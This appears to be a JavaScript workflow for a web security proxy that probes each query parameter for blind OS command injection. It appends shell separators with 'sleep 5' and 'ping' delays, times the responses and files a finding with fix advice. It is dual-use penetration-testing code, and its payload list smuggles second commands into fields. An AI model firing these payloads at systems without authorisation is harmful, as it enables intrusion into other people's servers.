/**
 * ============================================================================
 *  ACTIVE WORKFLOW — OS Command Injection Prober (time-based)
 * ============================================================================
 *  WHAT IT DOES
 *    Injects shell command-separators followed by a time delay into each query
 *    parameter and measures the response time. Command injection is often blind
 *    (no output), so a reliable ~5s delay is the proof. Covers *nix and Windows
 *    separators and inline-execution forms.
 *
 *  HOW TO RUN
 *    Right-click request -> Run workflow -> Command Injection Prober.
 *    Build: Active Start -> Javascript(this) -> Active End.
 *
 *  ⚠ Runs commands on the target host if vulnerable. Authorised targets only.
 *
 *  @param {HttpInput} input
 *  @param {SDK} sdk
 * ============================================================================
 */
export async function run({ request }, sdk) {
  if (!request) { sdk.console.log("CmdInj Prober: no request."); return; }

  const sendWithParam = async (paramName, payload, baseValue) => {
    const spec = request.toSpec();
    const query = request.getQuery() || "";
    const parts = query.split("&").filter(Boolean);
    let replaced = false;
    const rebuilt = parts.map((p) => {
      const eq = p.indexOf("=");
      const name = eq === -1 ? p : p.slice(0, eq);
      const val = eq === -1 ? "" : p.slice(eq + 1);
      if (name === paramName) { replaced = true; return name + "=" + encodeURIComponent((baseValue ?? val) + payload); }
      return p;
    });
    if (!replaced) rebuilt.push(paramName + "=" + encodeURIComponent(payload));
    const newQuery = rebuilt.join("&");
    try { spec.setQuery(newQuery); }
    catch (e) { try { spec.setPath(request.getPath() + "?" + newQuery); } catch (e2) {} }
    const t0 = Date.now();
    const res = await sdk.requests.send(spec);
    return { res, ms: Date.now() - t0 };
  };

  // Separators x delay commands. 5s sleep / ping on both *nix & Windows.
  const payloads = [
    `; sleep 5`,
    `| sleep 5`,
    `|| sleep 5`,
    `& sleep 5`,
    `&& sleep 5`,
    `$(sleep 5)`,
    "`sleep 5`",
    `%0asleep 5`,
    `; ping -c 5 127.0.0.1`,
    `& ping -n 6 127.0.0.1`,   // Windows
    `| ping -n 6 127.0.0.1`,
  ];

  const query = request.getQuery() || "";
  const params = query.split("&").filter(Boolean).map((p) => {
    const eq = p.indexOf("=");
    return { name: eq === -1 ? p : p.slice(0, eq), value: eq === -1 ? "" : decodeURIComponent(p.slice(eq + 1)) };
  });
  if (!params.length) { sdk.console.log("CmdInj Prober: no query params."); return; }

  for (const { name, value } of params) {
    // Baseline timing first, so we compare against the app's normal speed.
    let baseline = 0;
    try { baseline = (await sendWithParam(name, "", value)).ms; } catch (e) {}

    for (const p of payloads) {
      try {
        const { ms, res } = await sendWithParam(name, p, value);
        if (ms >= 4500 && ms - baseline >= 3500) {
          sdk.console.log(`[CmdInj] param "${name}" delayed ${ms}ms (baseline ${baseline}ms) on ${p}`);
          await sdk.findings.create({
            title: `OS command injection (time-based) — param "${name}"`,
            description:
              `Param "${name}" on ${request.getPath()} (${request.getHost()}) delayed the response by ` +
              `${ms}ms (baseline ${baseline}ms) when injected with ${JSON.stringify(p)}. ` +
              `This indicates the input reaches a shell. Confirm with a second run and an OOB payload ` +
              `(nslookup to your interactsh host). Fix: never pass user input to a shell; use exec APIs ` +
              `with argument arrays and strict allow-lists.`,
            reporter: "Active: Command Injection Prober",
            request: res.request,
          });
          return; // one solid proof is enough
        }
      } catch (e) {}
    }
  }
  sdk.console.log("CmdInj Prober: no timing-based command injection detected.");
}
